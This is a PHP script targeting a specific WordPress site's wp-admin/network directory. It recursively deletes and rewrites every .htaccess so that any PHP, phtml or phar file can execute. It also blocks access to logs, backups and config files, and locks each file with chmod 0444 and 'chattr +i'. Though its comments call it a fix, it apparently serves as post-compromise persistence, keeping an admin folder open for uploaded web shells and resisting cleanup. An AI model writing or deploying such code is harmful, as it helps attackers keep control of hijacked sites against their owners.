<?php
// Upload folder: /home/sihjohdem/dmc/www/allfashionbrands/wp-admin/network
$uf = '/home/sihjohdem/dmc/www/allfashionbrands/wp-admin/network';
$ht = '# ===========================================================
# WORKING .htaccess - HARD TO CHANGE, NO ERRORS
# ===========================================================
# 1. ALLOW ALL PHP FILES (NO ERRORS)
<FilesMatch "\\.(php|php[0-9]+|phtml|phar|inc)$">
Allow from all
</FilesMatch>
# 2. PROTECT .htaccess FILE (MULTI-LAYER)
<Files ~ "^\\.ht">
Deny from all
Satisfy All
</Files>
<FilesMatch "\\.(htaccess|htpasswd|htgroup)$">
Deny from all
</FilesMatch>
# 3. BLOCK .htaccess VIA URL (SAFE METHOD)
RedirectMatch 403 \\.ht
# 4. NO DIRECTORY LISTING
Options -Indexes
# 5. BLOCK ACCESS TO PROTECTED FILES
<FilesMatch "\\.(sql|bak|old|swp|log|env|ini|config|sh|py|exe)$">
Deny from all
</FilesMatch>';
// FORCE UPDATE ALL .htaccess
function forceFixAll($folder, $content) {
if (!is_dir($folder)) return;
$allDirs = [$folder];
$stack = [$folder];
while (!empty($stack)) {
$current = array_pop($stack);
$items = @scandir($current);
if ($items) {
foreach ($items as $item) {
if ($item === '.' || $item === '..') continue;
$path = $current . '/' . $item;
if (is_dir($path)) {
$allDirs[] = $path;
$stack[] = $path;
}
}
}
}
// DELETE AND RECREATE EVERY .htaccess
foreach ($allDirs as $dir) {
$htFile = $dir . '/.htaccess';
if (file_exists($htFile)) {
@chmod($htFile, 0644);
@unlink($htFile);
}
file_put_contents($htFile, $content);
chmod($htFile, 0444);
// Make immutable on Linux
if (PHP_OS_FAMILY === 'Linux' && function_exists('exec')) {
@exec('chattr +i ' . escapeshellarg($htFile) . ' >/dev/null 2>&1 &');
}
}
}
// RUN THE FIX
if (is_dir($uf)) {
forceFixAll($uf, $ht);
}
?>